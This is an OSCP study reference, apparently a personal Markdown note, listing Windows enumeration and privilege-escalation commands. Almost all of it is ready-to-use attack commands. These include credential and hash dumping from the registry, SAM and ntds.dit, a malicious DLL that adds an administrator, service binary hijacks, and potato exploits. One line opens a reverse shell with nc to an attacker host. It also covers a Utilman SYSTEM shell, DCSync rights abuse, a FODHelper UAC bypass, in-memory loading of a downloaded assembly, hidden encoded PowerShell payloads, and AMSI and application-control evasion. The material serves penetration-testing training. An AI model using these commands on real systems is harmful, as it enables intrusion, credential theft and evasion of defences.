---
title: Windows enumeration and privilege escalation
description: Commands preserved from the original reference. Replace angle-bracket
  placeholders before running; check your installed tool’s help for version-specific
  options.
tags:
  - oscp
  - reference
---

# Windows enumeration and privilege escalation

[[README#Practice exam workflow|Practice methodology]] · [[OSCP/Reference/00-Reference-Index|Reference index]]

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options.

## Windows enumeration

```powershell
whoami /all                                                                                                                                      # show user privileges and groups
systeminfo                                                                                                                                       # show OS, patch, and domain info
net accounts && net user && net user /domain                                                                                                     # enumerate account policy and users
Get-LocalUser; Get-LocalGroup; Get-LocalGroupMember <GROUP>                                                                                      # enumerate local users and groups
Get-Service                                                                                                                                      # list services
Get-Process                                                                                                                                      # list running processes
tree /f C:\Users\                                                                                                                                # list user profile files
tasklist /SVC                                                                                                                                    # map processes to services
sc query                                                                                                                                         # query service states
schtasks /query /fo LIST /v                                                                                                                      # list scheduled tasks verbosely
$ts = New-Object -ComObject Schedule.Service; $ts.Connect(); $ts.GetFolder('<TASK_FOLDER>').GetTask('<TASK_NAME>').Definition | Format-List *    # scheduled task definition
wmic qfe get Caption,Description,HotFixID,InstalledOn                                                                                            # list installed hotfixes
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"                                                                           # check Winlogon secrets

# Hidden files
dir /a && dir /a:h && powershell ls -force    # reveal hidden files

# Installed applications
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname    # list installed 32-bit apps
```

## .NET binary analysis

```bash
monodis --output=<OUTPUT>.il <ASSEMBLY>.exe    # disassemble .NET assembly to IL for review
ilspycmd -p -o <OUTPUT_DIR> <ASSEMBLY>.exe     # decompile .NET assembly to C# project
```

## Windows credential harvesting

```powershell
cmdkey /list                                                              # list saved Windows credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"    # check autologon credentials
reg query HKLM /f password /t REG_SZ /s                                   # search machine registry for passwords
reg query HKCU /f password /t REG_SZ /s                                   # search user registry for passwords

# PowerShell history
(Get-PSReadlineOption).HistorySavePath                                                                      # show PowerShell history path
type C:\Users\%username%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt    # read PowerShell history

# Find passwords
findstr /si password *.xml *.ini *.txt                                                                                                  # search common text files for passwords
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue                                                    # find KeePass databases
Get-ChildItem -Path C:\Users\<USERNAME>\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue    # find user documents

# Unattended install / sysprep leftovers (Base64-encoded, not encrypted, local admin creds)
type C:\Windows\Panther\Unattend.xml                                               # also Unattended.xml, sysprep.inf, sysprep.xml
dir /s /b C:\*unattend*.xml C:\*sysprep*.xml 2>nul                                  # hunt for leftover answer files

# Group Policy Preferences (GPP) cpassword in SYSVOL (MS14-025 stops new ones, not old files)
findstr /S /I cpassword %LOGONSERVER%\sysvol\*.xml                                  # find legacy GPP passwords (decrypt with gpp-decrypt)

# Dump hashes
reg save hklm\system system.hive                                # save SYSTEM hive
reg save hklm\sam sam.hive                                      # save SAM hive
impacket-secretsdump -sam sam.hive -system system.hive LOCAL    # dump local hashes from hives
```

GPP `cpassword` values use Microsoft's published 32-byte AES key — decrypt with [[OSCP/Reference/Credentials#Group Policy Preferences (GPP)|gpp-decrypt]].

## Automated privesc enumeration

```powershell
# PowerUp — modifiable services/binaries, writable registry autoruns, unattend creds, DLL hijacks
powershell -ep bypass -c "IEX(gc .\PowerUp.ps1 -Raw); Invoke-AllChecks"
```

- **PowerUp** (PowerSploit): modifiable service binaries/paths, writable registry keys, autologon creds, DLL-hijack candidates.
- **BeRoot** — cross-platform misconfiguration finder.
- **Watson** — missing .NET/KB patches mapped to local exploits.
- **LOLBAS** — the Windows equivalent of GTFOBins; abuse trusted binaries (for example `bitsadmin` to download/copy/execute). Project: <https://lolbas-project.github.io/>.

Run these alongside WinPEAS / `whoami /priv`; treat every finding as a hypothesis to validate, not proof.

## Windows privilege escalation

### AlwaysInstallElevated

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer    # check current-user AlwaysInstallElevated policy
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer    # check local-machine AlwaysInstallElevated policy
msiexec /quiet /qn /i <PAYLOAD>.msi                             # silently install MSI payload if both keys are enabled
```

### DLL hijacking

```bash
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}    # list running service paths
icacls .\PATH\TO\BINARY\<BINARY>.exe                                                                               # check binary permissions

# customdll.cpp:
# int main() { system("net user <USERNAME> <PASSWORD> /add"); system("net localgroup administrators <USERNAME> /add"); }
x86_64-w64-mingw32-gcc customdll.cpp --shared -o customdll.dll    # compile malicious DLL
Restart-Service <SERVICE>                                         # restart service to load DLL
```

### Weak service permissions (accesschk)

If your account can reconfigure a service, point its binary at your payload and restart it (runs as the service account, often SYSTEM).

```bash
whoami /priv                                                        # check privileges first
accesschk.exe -uwcqv "<USERNAME>" *                                 # services the user can modify (Sysinternals; -accepteula once)
accesschk.exe -ucqv <SERVICE>                                       # inspect one service's permissions
sc qc <SERVICE>                                                     # read current BINARY_PATH_NAME
sc config <SERVICE> binpath= "C:\Windows\Temp\payload.exe"          # repoint the service binary (note the space after binpath=)
net stop <SERVICE> && net start <SERVICE>                           # restart to execute as the service account
```

### Unquoted service paths

```bash
wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v """        # find unquoted service paths outside Windows
icacls "C:\"                                                                              # check root directory write permissions
icacls "C:\Program Files"    # check Program Files write permissions
# Drop malicious exe in writable path segment, restart service
Start-Service <SERVICE>    # restart service to trigger path hijack
```

### SeBackupPrivilege

```bash
reg save hklm\system C:\Users\<USERNAME>\system.hive            # copy SYSTEM hive with backup privilege
reg save hklm\sam C:\Users\<USERNAME>\sam.hive                  # copy SAM hive with backup privilege
impacket-secretsdump -sam sam.hive -system system.hive LOCAL    # extract hashes from copied hives

# diskshadow / vssadmin method for ntds.dit (volume shadow copy)
vssadmin create shadow /for=C:                                          # create a C: shadow copy, then copy ntds.dit from its device path
diskshadow /s script.txt                                                # scripted shadow copy (alternative to vssadmin)
Copy-FileSebackupPrivilege z:\Windows\NTDS\ntds.dit C:\temp\ntds.dit    # copy ntds.dit with backup privilege
impacket-secretsdump -sam sam -system system -ntds ntds.dit LOCAL       # dump domain hashes offline
```

### SeImpersonate / SeAssignPrimaryToken

```bash
.\RogueWinRM.exe -p "C:\nc64.exe" -a "-e cmd.exe <LHOST> <LPORT>"           # abuse WinRM impersonation for shell
.\GodPotato-NET4.exe -cmd '<COMMAND>'                                       # run command via GodPotato
.\PrintSpoofer64.exe -i -c powershell                                       # spawn SYSTEM PowerShell via PrintSpoofer
.\JuicyPotatoNG.exe -t * -p "C:\Windows\system32\cmd.exe" -a "/c whoami"    # test JuicyPotatoNG execution
```

### SeTakeOwnershipPrivilege

```bash
takeown /f C:\Windows\System32\Utilman.exe                  # take ownership of Utilman
icacls C:\Windows\System32\Utilman.exe /grant Everyone:F    # grant write access to Utilman
copy cmd.exe utilman.exe                                    # click Ease of Access on logon screen for SYSTEM shell
```

### writeDACL

```powershell
$SecPassword = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force                               # convert password to secure string
$Cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $SecPassword)    # build domain credential
Add-ObjectACL -PrincipalIdentity <USERNAME> -Credential $Cred -Rights DCSync                         # grant DCSync rights
```

### Enable RDP / WinRM

```powershell
# RDP
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f    # enable RDP logons
netsh advfirewall firewall set rule group="remote desktop" new enable=yes                                     # allow RDP firewall rules

# WinRM
winrm quickconfig    # enable WinRM listener
```

## UAC bypass (FODHelper)

> [!note] Use when you're a member of the local Administrators group but running in a medium-integrity (unelevated) context — `whoami /groups` shows the Administrators SID as *deny-only* / UAC filtered. This gets you to high integrity without a password prompt. Fails if you're not actually an admin.

```powershell
# Confirm UAC is filtering your admin token
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA

# Hijack the ms-settings handler that fodhelper auto-elevates
reg add HKCU\Software\Classes\ms-settings\shell\open\command /v DelegateExecute /t REG_SZ /f
reg add HKCU\Software\Classes\ms-settings\shell\open\command /d "C:\Windows\Temp\<PAYLOAD>.exe" /f

fodhelper.exe                                                           # auto-elevates, runs your payload as high integrity

# Cleanup
reg delete HKCU\Software\Classes\ms-settings /f
```

UAC has four notification levels: High, Medium (default), Low, Never Notify. Bypass approaches: DLL search-order hijacking, auto-elevating handler hijacks (FODHelper above), social-engineering the consent prompt, and `UACME` (hfiref0x) which bundles 30+ techniques. CVE-2019-1388 works on older hosts. SeImpersonate escalation lives under [[#SeImpersonate / SeAssignPrimaryToken|SeImpersonate → SYSTEM]].

## PowerShell tricks

```powershell
Set-ExecutionPolicy remotesigned                                        # allow locally created scripts
powershell.exe -noprofile -executionpolicy bypass -file .\<FILE>.ps1    # run script with policy bypass
Import-Module .\<FILE>                                                  # import PowerShell module

# Switching user context
$password = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force                      # convert plaintext password
$cred = New-Object System.Management.Automation.PSCredential("<USERNAME>", $password)    # build credential object
Enter-PSSession -ComputerName <RHOST> -Credential $cred                                  # start remote PowerShell session

# Execute remote commands as another user
$pass = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force                                # convert domain password
$cred = New-Object System.Management.Automation.PSCredential ("<DOMAIN>\<USERNAME>", $pass)    # build domain credential
Invoke-Command -computername <COMPUTERNAME> -Credential $cred -command {whoami}                # run remote command as user

# .NET Reflection
$bytes = (Invoke-WebRequest "http://<LHOST>/<FILE>.exe" -UseBasicParsing).Content    # download assembly bytes
$assembly = [System.Reflection.Assembly]::Load($bytes)                               # load assembly in memory

# Base64 encode command
$Text = 'IEX(...)'                                          # define PowerShell payload text
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)    # encode payload as UTF-16LE bytes
$EncodedText = [Convert]::ToBase64String($Bytes)            # base64 encode payload
powershell -nop -w hidden -e $EncodedText                   # execute encoded PowerShell payload
```

## AV/EDR and application-control bypass

Scope these to the one or two products the target actually runs — recon the AV/EDR first, then test your payloads against a copy in your own lab rather than public scanners (VirusTotal shares samples with vendors).

### AMSI downgrade

AMSI (script-content scanning) was added in PowerShell v3. If v2 is still installed, it runs without AMSI integration:

```powershell
powershell.exe -Version 2 -nop -w hidden -c "<COMMAND>"    # run under PS v2, which predates AMSI
```

Bypassing AMSI only defeats script-content scanning — the AV/EDR engine itself still has to be evaded.

### MSBuild inline tasks (application-control bypass)

`MSBuild.exe` ships with the .NET Framework and is Microsoft-signed, so it is frequently allowed by AppLocker/WDAC. It compiles and runs arbitrary C# from an inline task inside a `.csproj`/`.xml` project file — no compiler or separate binary needed:

```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe <PROJECT>.xml    # compile+run the inline task's C# at build time
```

Application control (AppLocker, Carbon Black) decides by file path, hash, or signer — so a signed LOLBIN like MSBuild, or relocating/altering a blocked file, can slip past path/hash rules. See [MSBuild inline-task docs](https://learn.microsoft.com/visualstudio/msbuild/msbuild-inline-tasks).
